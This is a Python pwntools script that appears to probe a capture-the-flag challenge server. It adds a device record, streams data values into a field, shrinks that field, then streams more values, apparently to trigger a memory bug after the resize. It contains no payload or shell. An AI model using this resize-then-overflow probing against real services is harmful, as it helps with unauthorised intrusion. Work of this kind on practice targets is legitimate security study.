from pwn import *

HOST = "tcp.sasc.tf"
PORT = 6767
SN = b"SHCTDDJ0000001"

context.log_level = "info"


def recv_menu(io):
    """
    Read until the actual menu prompt.
    """
    data = io.recvuntil(b">> ", timeout=3)
    if not data:
        log.failure("Timeout waiting for menu")
        io.close()
        raise SystemExit

    return data


def choose(io, n):
    recv_menu(io)
    log.info("MENU -> %d", n)
    io.sendline(str(n).encode())


def add_tddj(io):
    choose(io, 3)

    data = io.recvuntil(b">> ", timeout=3)
    print(data.decode(errors="replace"))

    log.info("SERIAL -> %r", SN)
    io.sendline(SN)


def show_state(io):
    choose(io, 2)

    data = io.recvuntil(b">> ", timeout=3)
    print(data.decode(errors="replace"))

    return data


def resize_dat(io, size):
    choose(io, 4)

    data = io.recvuntil(b">> ", timeout=3)
    print(data.decode(errors="replace"))

    # field selection
    io.sendline(b"dat")

    data = io.recvuntil(b">> ", timeout=3)
    print(data.decode(errors="replace"))

    log.info("RESIZE -> %d", size)
    io.sendline(str(size).encode())


def stream_dat(io, values):
    choose(io, 6)

    data = io.recvuntil(b">> ", timeout=3)
    print(data.decode(errors="replace"))

    body = b"14:" + SN + b"d3:datl"

    for value in values:
        body += b"f" + str(value).encode() + b"q"

    body += b"qqq"

    log.info("STREAM -> %r", body)
    io.sendline(body)


def main():
    io = remote(HOST, PORT)

    add_tddj(io)

    log.info("Initial state")
    show_state(io)

    log.info("Sending values 1..16")
    stream_dat(io, range(1, 17))

    log.info("State after stream")
    show_state(io)

    log.info("Resize -> 8")
    resize_dat(io, 8)

    log.info("State after resize")
    show_state(io)

    log.info("Sending values 100..111")
    stream_dat(io, range(100, 112))

    log.info("State after second stream")
    show_state(io)

    io.close()


if __name__ == "__main__":
    main()
